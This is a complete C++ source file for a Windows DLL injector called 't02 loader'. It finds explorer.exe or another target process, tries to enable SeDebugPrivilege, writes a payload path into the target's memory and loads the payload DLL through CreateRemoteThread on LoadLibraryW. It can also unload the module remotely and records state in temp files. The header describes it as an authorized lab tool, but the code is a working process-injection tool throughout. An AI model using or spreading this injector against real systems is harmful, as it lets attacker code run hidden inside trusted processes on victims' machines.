// t02 loader - remote-thread DLL loader for Windows, Win32 API only.

#define _WIN32_WINNT 0x0601
#define WIN32_LEAN_AND_MEAN
//
// Authorized lab use: assumes an isolated Windows VM where the operator has
// permission to instrument the desktop shell (explorer.exe). No persistence,
// no network activity, no anti-detection.
//
// Default action:
//   1. find the target process (explorer.exe)
//   2. allocate a UTF-16 path buffer in the target (VirtualAllocEx)
//   3. CreateRemoteThread on the target's kernel32!LoadLibraryW
//   4. verify the module appears in the target's module list
//
// Extra modes:
//   --list     print whether the payload is loaded in the target
//   --unload   remotely call the target's kernel32!FreeLibrary on the module
//   --stop     write the payload's stop flag and exit
//
// Build (MinGW-w64):
//   x86_64-w64-mingw32-g++ -O2 -static -o dist/loader_x64.exe src/loader.cpp -lshell32
//   i686-w64-mingw32-g++   -O2 -static -o dist/loader_x86.exe src/loader.cpp -lshell32

#include <windows.h>
#include <shellapi.h>
#include <tlhelp32.h>
#include <strsafe.h>
#include <stdlib.h>
#include <wchar.h>
#include <stdarg.h>

#define EXIT_OK 0
#define EXIT_FAIL 1
#define EXIT_USAGE 2

namespace {

constexpr DWORD kPathMax = 2048;

HANDLE g_out = nullptr;

void OutW(const wchar_t* s) {
    if (!g_out) return;
    DWORD mode = 0;
    if (GetConsoleMode(g_out, &mode)) {
        DWORD written = 0;
        WriteConsoleW(g_out, s, (DWORD)lstrlenW(s), &written, nullptr);
    } else {
        char buf[8192];
        int n = WideCharToMultiByte(CP_UTF8, 0, s, -1, buf, (int)sizeof(buf), nullptr, nullptr);
        if (n > 1) {
            DWORD written = 0;
            WriteFile(g_out, buf, (DWORD)(n - 1), &written, nullptr);
        }
    }
}

void OutLine(const wchar_t* s) {
    OutW(s);
    OutW(L"\r\n");
}

void OutFmt(const wchar_t* fmt, ...) {
    wchar_t buf[2048];
    va_list ap;
    va_start(ap, fmt);
    StringCchVPrintfW(buf, ARRAYSIZE(buf), fmt, ap);
    va_end(ap);
    OutLine(buf);
}

void ErrFmt(const wchar_t* what, DWORD code) {
    wchar_t msg[1024] = {0};
    DWORD n = FormatMessageW(FORMAT_MESSAGE_FROM_SYSTEM | FORMAT_MESSAGE_IGNORE_INSERTS,
                             nullptr, code, 0, msg, ARRAYSIZE(msg), nullptr);
    while (n > 0 && (msg[n - 1] == L'\r' || msg[n - 1] == L'\n' || msg[n - 1] == L' ')) {
        msg[--n] = 0;
    }
    OutFmt(L"[!] %s failed: %lu (%s)", what, code, msg);
}

bool GetExeDir(wchar_t* out, size_t cch) {
    wchar_t path[kPathMax];
    DWORD n = GetModuleFileNameW(nullptr, path, kPathMax);
    if (!n || n >= kPathMax) return false;
    DWORD i = n;
    while (i > 0 && path[i - 1] != L'\\' && path[i - 1] != L'/') --i;
    if (i == 0) return false;
    path[i] = 0;
    return SUCCEEDED(StringCchCopyW(out, cch, path));
}

const wchar_t* BaseNameW(const wchar_t* path) {
    const wchar_t* base = path;
    for (const wchar_t* p = path; *p; ++p) {
        if (*p == L'\\' || *p == L'/') base = p + 1;
    }
    return base;
}

bool FileExists(const wchar_t* path) {
    DWORD attr = GetFileAttributesW(path);
    return attr != INVALID_FILE_ATTRIBUTES && !(attr & FILE_ATTRIBUTE_DIRECTORY);
}

bool TempT02Dir(wchar_t* out, size_t cch) {
    wchar_t tmp[MAX_PATH];
    DWORD n = GetTempPathW(ARRAYSIZE(tmp), tmp);
    if (!n || n >= ARRAYSIZE(tmp)) return false;
    if (FAILED(StringCchPrintfW(out, cch, L"%st02", tmp))) return false;
    CreateDirectoryW(out, nullptr);
    return true;
}

bool StopFlagPath(wchar_t* out, size_t cch) {
    wchar_t dir[kPathMax];
    if (!TempT02Dir(dir, ARRAYSIZE(dir))) return false;
    return SUCCEEDED(StringCchPrintfW(out, cch, L"%s\\stop.flag", dir));
}

void WriteStopFlag() {
    wchar_t path[kPathMax];
    if (!StopFlagPath(path, ARRAYSIZE(path))) return;
    HANDLE f = CreateFileW(path, GENERIC_WRITE,
                           FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                           nullptr, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (f != INVALID_HANDLE_VALUE) CloseHandle(f);
}

// State file is ANSI on purpose: uninstall.bat reads it with `for /f`.
void WriteState(const wchar_t* result, const wchar_t* target, DWORD pid,
                const wchar_t* dll, ULONG_PTR base) {
    wchar_t dir[kPathMax], file[kPathMax], line[4096];
    if (!TempT02Dir(dir, ARRAYSIZE(dir))) return;
    if (FAILED(StringCchPrintfW(file, ARRAYSIZE(file), L"%s\\state.txt", dir))) return;

    SYSTEMTIME st;
    GetLocalTime(&st);
    StringCchPrintfW(line, ARRAYSIZE(line),
                     L"RESULT=%s\r\nTARGET=%s\r\nPID=%lu\r\nDLL=%s\r\nBASE=0x%p\r\n"
                     L"MODE=remote-thread-loadlibrary\r\n"
                     L"TIME=%04u-%02u-%02uT%02u:%02u:%02u\r\n",
                     result, target, pid, dll, (void*)base,
                     st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond);

    char ansi[4096];
    int n = WideCharToMultiByte(CP_ACP, 0, line, -1, ansi, (int)sizeof(ansi), nullptr, nullptr);
    if (n <= 1) return;
    HANDLE f = CreateFileW(file, GENERIC_WRITE, FILE_SHARE_READ, nullptr,
                           CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (f == INVALID_HANDLE_VALUE) return;
    DWORD written = 0;
    WriteFile(f, ansi, (DWORD)(n - 1), &written, nullptr);
    CloseHandle(f);
}

DWORD FindProcess(const wchar_t* exeName) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W pe{};
    pe.dwSize = sizeof(pe);
    DWORD pid = 0;
    if (Process32FirstW(snap, &pe)) {
        do {
            if (lstrcmpiW(pe.szExeFile, exeName) == 0) {
                pid = pe.th32ProcessID;
                break;
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return pid;
}

DWORD WaitForProcess(const wchar_t* exeName, int seconds) {
    ULONGLONG deadline = GetTickCount64() + (ULONGLONG)(seconds > 0 ? seconds : 0) * 1000;
    for (;;) {
        DWORD pid = FindProcess(exeName);
        if (pid) return pid;
        if (GetTickCount64() >= deadline) return 0;
        Sleep(250);
    }
}

bool FindModuleBase(DWORD pid, const wchar_t* baseName, ULONG_PTR* base) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
    if (snap == INVALID_HANDLE_VALUE) return false;
    MODULEENTRY32W me{};
    me.dwSize = sizeof(me);
    bool found = false;
    if (Module32FirstW(snap, &me)) {
        do {
            if (lstrcmpiW(me.szModule, baseName) == 0) {
                *base = (ULONG_PTR)me.modBaseAddr;
                found = true;
                break;
            }
        } while (Module32NextW(snap, &me));
    }
    CloseHandle(snap);
    return found;
}

// Kernel32 is mapped at the same address in processes of the same
// architecture on one boot, but compute the target address from the target's
// own kernel32 base + local offset to be independent of ASLR details.
ULONG_PTR RemoteProcAddress(DWORD pid, const wchar_t* moduleName,
                            HMODULE localModule, FARPROC localProc) {
    ULONG_PTR remoteBase = 0;
    if (FindModuleBase(pid, moduleName, &remoteBase) && remoteBase) {
        return remoteBase + ((ULONG_PTR)localProc - (ULONG_PTR)localModule);
    }
    return (ULONG_PTR)localProc;
}

bool EnableSeDebug() {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token))
        return false;
    TOKEN_PRIVILEGES tp{};
    tp.PrivilegeCount = 1;
    LookupPrivilegeValueW(nullptr, L"SeDebugPrivilege", &tp.Privileges[0].Luid);
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    BOOL ok = AdjustTokenPrivileges(token, FALSE, &tp, sizeof(tp), nullptr, nullptr);
    CloseHandle(token);
    return ok && GetLastError() != ERROR_NOT_ALL_ASSIGNED;
}

HANDLE OpenTarget(DWORD pid) {
    DWORD access = PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION |
                   PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ;
    HANDLE h = OpenProcess(access, FALSE, pid);
    if (!h) {
        EnableSeDebug();
        h = OpenProcess(access, FALSE, pid);
    }
    return h;
}

// Returns the PE machine type, or 0 on parse failure.
WORD ReadDllMachine(const wchar_t* path) {
    HANDLE f = CreateFileW(path, GENERIC_READ,
                           FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                           nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (f == INVALID_HANDLE_VALUE) return 0;
    IMAGE_DOS_HEADER dos{};
    IMAGE_FILE_HEADER fh{};
    DWORD sig = 0, r = 0;
    WORD machine = 0;
    if (ReadFile(f, &dos, sizeof(dos), &r, nullptr) && r == sizeof(dos) &&
        dos.e_magic == IMAGE_DOS_SIGNATURE &&
        SetFilePointer(f, dos.e_lfanew, nullptr, FILE_BEGIN) != INVALID_SET_FILE_POINTER &&
        ReadFile(f, &sig, sizeof(sig), &r, nullptr) && r == sizeof(sig) &&
        sig == IMAGE_NT_SIGNATURE &&
        ReadFile(f, &fh, sizeof(fh), &r, nullptr) && r == sizeof(fh)) {
        machine = fh.Machine;
    }
    CloseHandle(f);
    return machine;
}

bool CheckPayloadArch(const wchar_t* dllPath, const wchar_t* target) {
    WORD machine = ReadDllMachine(dllPath);
    if (!machine) {
        OutFmt(L"[!] %s is not a readable PE file", dllPath);
        return false;
    }
#ifdef _WIN64
    const wchar_t* expectedName = L"x64";
    WORD expected = IMAGE_FILE_MACHINE_AMD64;
#else
    const wchar_t* expectedName = L"x86";
    WORD expected = IMAGE_FILE_MACHINE_I386;
#endif
    if (machine != expected) {
        OutFmt(L"[!] payload machine 0x%04X does not match loader (%s, 0x%04X)",
               machine, expectedName, expected);
        OutFmt(L"[!] the payload and the %s process must share one architecture",
               target);
        return false;
    }
    return true;
}

// Locate the module by basename, then call LoadLibraryW inside the target.
bool InjectDll(HANDLE hProc, DWORD pid, const wchar_t* dllPath, int timeoutSec,
               ULONG_PTR* loadedBase) {
    HMODULE k32 = GetModuleHandleW(L"kernel32.dll");
    if (!k32) {
        ErrFmt(L"GetModuleHandleW(kernel32)", GetLastError());
        return false;
    }
    FARPROC localLoad = GetProcAddress(k32, "LoadLibraryW");
    if (!localLoad) {
        ErrFmt(L"GetProcAddress(LoadLibraryW)", GetLastError());
        return false;
    }
    ULONG_PTR remoteLoad = RemoteProcAddress(pid, L"kernel32.dll", k32, localLoad);
    OutFmt(L"[*] remote LoadLibraryW @ 0x%p", (void*)remoteLoad);

    DWORD bytes = (DWORD)((lstrlenW(dllPath) + 1) * sizeof(wchar_t));
    LPVOID remoteMem = VirtualAllocEx(hProc, nullptr, bytes, MEM_COMMIT | MEM_RESERVE,
                                      PAGE_READWRITE);
    if (!remoteMem) {
        ErrFmt(L"VirtualAllocEx", GetLastError());
        return false;
    }
    SIZE_T written = 0;
    if (!WriteProcessMemory(hProc, remoteMem, dllPath, bytes, &written) ||
        written != bytes) {
        ErrFmt(L"WriteProcessMemory", GetLastError());
        VirtualFreeEx(hProc, remoteMem, 0, MEM_RELEASE);
        return false;
    }

    HANDLE th = CreateRemoteThread(hProc, nullptr, 0,
                                   (LPTHREAD_START_ROUTINE)remoteLoad, remoteMem, 0,
                                   nullptr);
    if (!th) {
        ErrFmt(L"CreateRemoteThread", GetLastError());
        VirtualFreeEx(hProc, remoteMem, 0, MEM_RELEASE);
        return false;
    }

    DWORD wait = WAIT_TIMEOUT, code = 0;
    wait = WaitForSingleObject(th, timeoutSec > 0 ? (DWORD)timeoutSec * 1000 : INFINITE);
    GetExitCodeThread(th, &code);
    CloseHandle(th);

    if (wait == WAIT_OBJECT_0) {
        VirtualFreeEx(hProc, remoteMem, 0, MEM_RELEASE);
    } else {
        OutLine(L"[!] remote thread did not finish in time; leaving path buffer allocated");
    }

    const wchar_t* baseName = BaseNameW(dllPath);
    ULONG_PTR base = 0;
    if (FindModuleBase(pid, baseName, &base)) {
        *loadedBase = base;
        OutFmt(L"[+] %s loaded in target @ 0x%p", baseName, (void*)base);
        return true;
    }
    OutFmt(L"[!] %s is not in the target module list (thread exit=0x%lX) - LoadLibrary failed",
           baseName, code);
    return false;
}

bool UnloadDll(HANDLE hProc, DWORD pid, const wchar_t* dllPath, int settleSec) {
    const wchar_t* baseName = BaseNameW(dllPath);
    ULONG_PTR base = 0;
    if (!FindModuleBase(pid, baseName, &base)) {
        OutFmt(L"[*] %s is not loaded in target - nothing to unload", baseName);
        return true;
    }

    if (settleSec > 0) {
        WriteStopFlag();
        OutFmt(L"[*] stop flag written; waiting %d s for payload worker to exit", settleSec);
        Sleep((DWORD)settleSec * 1000);
    }

    HMODULE k32 = GetModuleHandleW(L"kernel32.dll");
    FARPROC localFree = GetProcAddress(k32, "FreeLibrary");
    if (!localFree) {
        ErrFmt(L"GetProcAddress(FreeLibrary)", GetLastError());
        return false;
    }
    ULONG_PTR remoteFree = RemoteProcAddress(pid, L"kernel32.dll", k32, localFree);
    OutFmt(L"[*] remote FreeLibrary @ 0x%p, module base 0x%p", (void*)remoteFree,
           (void*)base);

    HANDLE th = CreateRemoteThread(hProc, nullptr, 0,
                                   (LPTHREAD_START_ROUTINE)remoteFree, (LPVOID)base, 0,
                                   nullptr);
    if (!th) {
        ErrFmt(L"CreateRemoteThread", GetLastError());
        return false;
    }
    DWORD wait = WaitForSingleObject(th, 15000);
    DWORD code = 0;
    GetExitCodeThread(th, &code);
    CloseHandle(th);
    if (wait != WAIT_OBJECT_0) {
        OutLine(L"[!] remote FreeLibrary timed out");
        return false;
    }
    OutFmt(L"[*] remote FreeLibrary returned %lu", code);

    ULONG_PTR still = 0;
    if (FindModuleBase(pid, baseName, &still)) {
        OutFmt(L"[!] still loaded @ 0x%p (refcount > 1 - repeat --unload or restart the target)",
               (void*)still);
        return false;
    }
    OutFmt(L"[+] %s unloaded from target", baseName);
    return true;
}

void PrintUsage() {
    OutLine(L"t02 loader - remote-thread DLL loader (authorized lab use)");
    OutLine(L"");
    OutLine(L"Usage:");
    OutLine(L"  loader.exe [--dll <path>] [--target <exe>] [--timeout <sec>] [--force]");
    OutLine(L"  loader.exe --list   [--dll <path>] [--target <exe>]");
    OutLine(L"  loader.exe --unload [--dll <path>] [--target <exe>] [--no-stop-wait]");
    OutLine(L"  loader.exe --stop");
    OutLine(L"");
    OutLine(L"  --dll        payload DLL (default: payload_x64.dll / payload_x86.dll next to loader)");
    OutLine(L"  --target     target process image name (default: explorer.exe)");
    OutLine(L"  --timeout    seconds to wait for the target process / remote thread (default 30)");
    OutLine(L"  --force      inject even if the module is already loaded (increments refcount)");
    OutLine(L"  --no-stop-wait  skip the 3 s stop-flag settle before --unload");
    OutLine(L"");
    OutLine(L"Exit codes: 0 ok, 1 failure, 2 usage.");
}

bool ResolveDllPath(const wchar_t* given, wchar_t* out, size_t cch) {
    wchar_t candidate[kPathMax];
    if (given) {
        if (!GetFullPathNameW(given, kPathMax, candidate, nullptr)) return false;
    } else {
        wchar_t dir[kPathMax];
        if (!GetExeDir(dir, ARRAYSIZE(dir))) return false;
#ifdef _WIN64
        const wchar_t* names[] = {L"payload_x64.dll", L"payload.dll"};
#else
        const wchar_t* names[] = {L"payload_x86.dll", L"payload.dll"};
#endif
        bool found = false;
        for (const wchar_t* name : names) {
            StringCchPrintfW(candidate, kPathMax, L"%s%s", dir, name);
            if (FileExists(candidate)) {
                found = true;
                break;
            }
        }
        if (!found) {
            StringCchPrintfW(candidate, kPathMax, L"%s%s", dir, names[0]);
        }
    }
    return StringCchCopyW(out, cch, candidate) == S_OK;
}

}  // namespace

int main() {
    g_out = GetStdHandle(STD_OUTPUT_HANDLE);

    int argc = 0;
    LPWSTR* argv = CommandLineToArgvW(GetCommandLineW(), &argc);
    if (!argv) {
        ErrFmt(L"CommandLineToArgvW", GetLastError());
        return EXIT_FAIL;
    }

    bool doList = false, doUnload = false, doStop = false, force = false;
    bool noStopWait = false;
    wchar_t dllArgBuf[kPathMax] = {0};
    wchar_t targetBuf[128] = {0};
    const wchar_t* dllArg = nullptr;
    StringCchCopyW(targetBuf, ARRAYSIZE(targetBuf), L"explorer.exe");
    const wchar_t* target = targetBuf;
    int timeoutSec = 30;

    for (int i = 1; i < argc; ++i) {
        const wchar_t* a = argv[i];
        if (lstrcmpiW(a, L"--dll") == 0 && i + 1 < argc) {
            StringCchCopyW(dllArgBuf, ARRAYSIZE(dllArgBuf), argv[++i]);
            dllArg = dllArgBuf;
        } else if (lstrcmpiW(a, L"--target") == 0 && i + 1 < argc) {
            StringCchCopyW(targetBuf, ARRAYSIZE(targetBuf), argv[++i]);
            target = targetBuf;
        } else if (lstrcmpiW(a, L"--timeout") == 0 && i + 1 < argc) {
            timeoutSec = (int)wcstol(argv[++i], nullptr, 10);
            if (timeoutSec < 1) timeoutSec = 1;
        } else if (lstrcmpiW(a, L"--list") == 0) {
            doList = true;
        } else if (lstrcmpiW(a, L"--unload") == 0) {
            doUnload = true;
        } else if (lstrcmpiW(a, L"--stop") == 0) {
            doStop = true;
        } else if (lstrcmpiW(a, L"--force") == 0) {
            force = true;
        } else if (lstrcmpiW(a, L"--no-stop-wait") == 0) {
            noStopWait = true;
        } else if (lstrcmpiW(a, L"--help") == 0 || lstrcmpiW(a, L"-h") == 0) {
            PrintUsage();
            LocalFree(argv);
            return EXIT_OK;
        } else {
            OutFmt(L"[!] unknown argument: %s", a);
            PrintUsage();
            LocalFree(argv);
            return EXIT_USAGE;
        }
    }
    LocalFree(argv);

    if ((doList ? 1 : 0) + (doUnload ? 1 : 0) + (doStop ? 1 : 0) > 1) {
        OutLine(L"[!] choose at most one of --list / --unload / --stop");
        return EXIT_USAGE;
    }

    if (doStop) {
        WriteStopFlag();
        OutLine(L"[*] stop flag written");
        return EXIT_OK;
    }

    wchar_t dllPath[kPathMax];
    if (!ResolveDllPath(dllArg, dllPath, ARRAYSIZE(dllPath))) {
        ErrFmt(L"GetFullPathNameW", GetLastError());
        return EXIT_FAIL;
    }
    if (!FileExists(dllPath)) {
        OutFmt(L"[!] payload DLL not found: %s", dllPath);
        return EXIT_FAIL;
    }

    DWORD pid = WaitForProcess(target, doList ? 0 : timeoutSec);
    if (!pid) {
        OutFmt(L"[!] target process %s not running", target);
        return EXIT_FAIL;
    }
    OutFmt(L"[*] target %s pid=%lu", target, pid);

    HANDLE hProc = OpenTarget(pid);
    if (!hProc) {
        ErrFmt(L"OpenProcess", GetLastError());
        return EXIT_FAIL;
    }

    const wchar_t* baseName = BaseNameW(dllPath);
    bool result = false;

    if (doList) {
        ULONG_PTR base = 0;
        if (FindModuleBase(pid, baseName, &base)) {
            OutFmt(L"[+] %s loaded @ 0x%p", baseName, (void*)base);
        } else {
            OutFmt(L"[-] %s not loaded in %s", baseName, target);
        }
        result = true;
    } else if (doUnload) {
        result = UnloadDll(hProc, pid, dllPath, noStopWait ? 0 : 3);
        WriteState(result ? L"unloaded" : L"unload-failed", target, pid, dllPath, 0);
    } else {
        ULONG_PTR existing = 0;
        if (!force && FindModuleBase(pid, baseName, &existing)) {
            OutFmt(L"[*] %s already loaded @ 0x%p - skipping (use --force to re-inject)",
                   baseName, (void*)existing);
            result = true;
        } else {
            if (!CheckPayloadArch(dllPath, target)) {
                CloseHandle(hProc);
                return EXIT_FAIL;
            }
            OutFmt(L"[*] injecting %s into %s (pid=%lu)", dllPath, target, pid);
            ULONG_PTR base = 0;
            result = InjectDll(hProc, pid, dllPath, timeoutSec, &base);
            WriteState(result ? L"loaded" : L"failed", target, pid, dllPath, base);
        }
    }

    CloseHandle(hProc);
    return result ? EXIT_OK : EXIT_FAIL;
}
